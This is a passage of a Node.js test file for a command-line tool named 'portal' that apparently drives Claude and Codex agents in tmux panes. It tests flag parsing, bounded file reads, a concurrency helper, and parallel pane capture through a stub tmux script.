      '--claude', '--codex', '--shell', '--agents', '--mcp', '--daemon',
      '--policy', '--audit', '--pane', '--no-pane']) assert.ok(result.stdout.includes(option));
    assert.match(result.stdout, /Usage:/);
    assert.match(result.stdout, /PORTAL_SERVER/);
    assert.match(result.stdout, /PORTAL_ROOM/);
    assert.match(result.stdout, /PORTAL_PANE/);
  }
});
test('CLI rejects unknown flags, missing values, and positional arguments', () => {
  const cli = fileURLToPath(new URL('../static/connect.mjs', import.meta.url));
  for (const args of [['--codxe'], ['--server'], ['--room', '--codex'],
    ['--root='], ['--mcp='], ['unexpected'], ['--codex=false']]) {
    const result = spawnSync(process.execPath, [cli,...args], {encoding:'utf8',timeout:5000});
    assert.equal(result.status, 2, JSON.stringify({args,...result}));
    assert.match(result.stderr, /portal --help/);
    assert.equal(result.stdout, '');
  }
});
test('CLI accepts equals syntax and repeated MCP options before runtime setup', () => {
  const cli = fileURLToPath(new URL('../static/connect.mjs', import.meta.url));
  const result = spawnSync(process.execPath, ['--no-experimental-websocket', cli,
    '--server=wss://portal.example', '--room=private', '--root=.',
    '--codex', '--claude', '--tmux', '--no-pane', '--daemon',
    '--mcp=first', '--mcp', 'second'], {encoding:'utf8',timeout:5000});
  assert.equal(result.status, 1);
  assert.match(result.stderr, /needs the global WebSocket/);
  assert.doesNotMatch(result.stderr, /Run portal --help/);
});

test('readHead reads at most maxBytes without slurping large files and handles small/empty files', () => {
  const { dir } = scratch();
  const emptyFile = path.join(dir, 'empty.txt');
  const smallFile = path.join(dir, 'small.txt');
  const largeFile = path.join(dir, 'large.bin');

  fs.writeFileSync(emptyFile, '');
  fs.writeFileSync(smallFile, 'hello world');
  // Create a 2 MiB sparse-ish / filled file and verify readHead reads only 1024 bytes.
  const fd = fs.openSync(largeFile, 'w');
  try {
    fs.writeSync(fd, Buffer.alloc(1024, 0x41), 0, 1024, 0);
    fs.writeSync(fd, Buffer.alloc(1024, 0x42), 0, 1024, 2 * 1024 * 1024 - 1024);
  } finally {
    fs.closeSync(fd);
  }

  assert.equal(readHead(emptyFile, 128).length, 0);
  assert.equal(readHead(smallFile, 128).toString('utf8'), 'hello world');
  const head = readHead(largeFile, 1024);
  assert.equal(head.length, 1024);
  assert.equal(head.toString('ascii'), 'A'.repeat(1024));
  assert.equal(readHead(largeFile, 0).length, 0);
});

test('mapWithConcurrency enforces concurrency bound and preserves item order', async () => {
  let active = 0;
  let peak = 0;
  const items = Array.from({ length: 20 }, (_, i) => i);
  const out = await mapWithConcurrency(items, 8, async (item) => {
    active++;
    peak = Math.max(peak, active);
    // Earlier items take slightly longer so out-of-order completion is guaranteed.
    await new Promise((r) => setTimeout(r, (20 - item) * 2));
    active--;
    return `pane-${item}`;
  });
  assert.ok(peak <= 8 && peak > 1, `expected 1 < peak <= 8, got ${peak}`);
  assert.deepEqual(out, items.map((i) => `pane-${i}`));
});

test('claude_list and codex_list capture panes in parallel while preserving pane order', async () => {
  const { dir } = scratch();
  const bin = path.join(dir, 'tmux');
  const activeDir = path.join(dir, 'active');
  fs.mkdirSync(activeDir);
  const peakFile = path.join(dir, 'peak.txt');
  fs.writeFileSync(peakFile, '0');
  const paneCount = 12;
  const claudeScreen = '────────────────────\n❯ \n';
  const codexScreen = CODEX_BOX;

  fs.writeFileSync(bin, `#!${process.execPath}
const fs = require('node:fs');
const path = require('node:path');
const [cmd, ...args] = process.argv.slice(2);
const activeDir = ${JSON.stringify(activeDir)};
const peakFile = ${JSON.stringify(peakFile)};
if (cmd === 'list-panes') {
  for (let i = 0; i < ${paneCount}; i++) {
    console.log('0:0.' + i + '\\tclaude\\t/work/' + i);
  }
  process.exit(0);
}
if (cmd === 'capture-pane') {
  const target = args[args.indexOf('-t') + 1];
  const idx = Number(target.split('.')[1]);
  const marker = path.join(activeDir, String(process.pid));
  fs.writeFileSync(marker, target);
  const cur = fs.readdirSync(activeDir).length;
  const prev = Number(fs.readFileSync(peakFile, 'utf8') || '0');
  if (cur > prev) fs.writeFileSync(peakFile, String(cur));
  // Earlier panes sleep slightly longer to prove output order is preserved.
  const delay = (${paneCount} - idx) * 8;
  setTimeout(() => {
    try { fs.unlinkSync(marker); } catch {}
    if (idx % 2 === 0) process.stdout.write(${JSON.stringify(claudeScreen)});
    else process.stdout.write(${JSON.stringify(codexScreen)});
  }, delay);
}
`, { mode: 0o755 });

  const oldPath = process.env.PATH;
  process.env.PATH = dir + path.delimiter + oldPath;
  try {
    const tools = makeExecTools({ claude: true, codex: true });
    const claudeOut = await tools.claude_list.run();
    const claudeIds = claudeOut.split('\n').map((l) => l.split(/\s+/)[0]);
    assert.deepEqual(claudeIds, ['0:0.0', '0:0.2', '0:0.4', '0:0.6', '0:0.8', '0:0.10']);

    const codexOut = await tools.codex_list.run();
    const codexIds = codexOut.split('\n').map((l) => l.split(/\s+/)[0]);
    assert.deepEqual(codexIds, ['0:0.1', '0:0.3', '0:0.5', '0:0.7', '0:0.9', '0:0.11']);

    const peak = Number(fs.readFileSync(peakFile, 'utf8'));
    assert.ok(peak <= 8 && peak > 1, `expected parallel capture 1 < peak <= 8, got ${peak}`);
  } finally {
    process.env.PATH = oldPath;
  }
});
